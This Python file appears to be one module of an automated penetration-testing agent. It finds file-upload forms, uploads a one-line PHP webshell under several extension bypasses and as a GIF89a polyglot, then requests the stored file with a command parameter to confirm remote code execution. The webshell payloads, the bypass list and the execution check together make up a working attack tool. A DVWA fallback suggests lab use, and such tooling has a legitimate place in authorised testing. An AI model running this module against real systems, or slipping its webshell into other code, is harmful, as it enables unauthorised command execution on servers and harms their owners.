#!/usr/bin/env python3
"""
File-upload RCE skill.

Finds upload forms on the surface, tries a ranked list of bypasses
(plain .php -> alternate handler extensions -> GIF89a polyglot), then proves
code execution by requesting the stored file with a command parameter.
"""
from __future__ import annotations

import re
from typing import Any, Dict, List, Optional, Tuple

from ..planner import Context, Skill
from ..protocol import Result

SHELL = b'<?php system($_GET["c"]); ?>'
POLYGLOT = b'GIF89a;\n<?php system($_GET["c"]); ?>'

# (filename, content, content-type)
ATTEMPTS: List[Tuple[str, bytes, str]] = [
    ("argus.php", SHELL, "application/x-php"),
    ("argus.phtml", SHELL, "application/x-php"),
    ("argus.php5", SHELL, "application/x-php"),
    ("argus.pht", SHELL, "application/x-php"),
    ("argus.phtml", POLYGLOT, "image/gif"),
]

SAVED_PATH_RE = re.compile(r"(?:SAVED|saved|stored|Uploaded)[^\n/]*(/[\w./-]+)")
ABS_PATH_RE = re.compile(r"(/uploads?/[\w.-]+|/files?/[\w.-]+|/hackable/uploads/[\w.-]+)")


class UploadRceSkill(Skill):
    name = "upload_rce"
    description = "Upload a webshell through an upload form and prove code execution."
    max_steps = 12

    def __init__(self):
        self._i = 0
        self._endpoint: Optional[Dict[str, Any]] = None
        self._saved_path: Optional[str] = None
        self._tested: List[str] = []

    def _upload_endpoints(self, ctx: Context) -> List[Dict[str, Any]]:
        eps = []
        for ep in ctx.fact("surface") or []:
            if ep.get("file_fields"):
                eps.append(ep)
        # Common fallback on DVWA-like apps only.
        base = (ctx.fact("base_url") or f"http://{ctx.target}").rstrip("/")
        if not eps and ctx.fact("web_app") == "dvwa":
            eps.append({"url": f"{base}/vulnerabilities/upload/", "file_fields": ["uploaded"], "method": "POST"})
        return eps

    def propose(self, ctx: Context) -> Optional[Dict[str, Any]]:
        if ctx.fact("webshell_url") or self._i >= len(ATTEMPTS):
            return None
        if self._endpoint is None:
            eps = self._upload_endpoints(ctx)
            self._endpoint = eps[0] if eps else None
            if self._endpoint is None:
                return None
        filename, content, ctype = ATTEMPTS[self._i]
        field = (self._endpoint.get("file_fields") or ["file"])[0]
        if self._saved_path:
            url = self._saved_path + "?c=id"
            self._tested.append(self._saved_path)
            self._saved_path = None
            return {"tool": "http_get", "target": url, "params": {"url": url}}
        return {
            "tool": "http_upload",
            "target": self._endpoint["url"],
            "params": {
                "url": self._endpoint["url"],
                "field": field,
                "filename": filename,
                "content": content,
                "content_type": ctype,
            },
        }

    def observe(self, ctx: Context, result: Result) -> None:
        text = result.data.get("text", "") or ""
        if self._tested and (self._tested[-1] + "?c=id") == (result.data.get("url") or ""):
            if not re.search(r"uid=\d+\(", text):
                self._i += 1  # probe completed and failed: move to next bypass
            if re.search(r"uid=\d+\(", text):
                url = self._tested[-1] + "?c="
                ctx.set_fact("webshell_url", url, source=self.name)
                ctx.validator.add(
                    title="upload_rce: webshell executed",
                    evidence=f"webshell at {url}\n{text[:500]}",
                    proof_level=3,
                )
            return
        m = SAVED_PATH_RE.search(text) or ABS_PATH_RE.search(text)
        if m:
            base = (ctx.fact("base_url") or f"http://{ctx.target}").rstrip("/")
            path = m.group(1)
            self._saved_path = path if path.startswith("http") else base + path
        self._i += 1

    def done(self, ctx: Context) -> bool:
        return bool(ctx.fact("webshell_url")) or self._i >= len(ATTEMPTS)
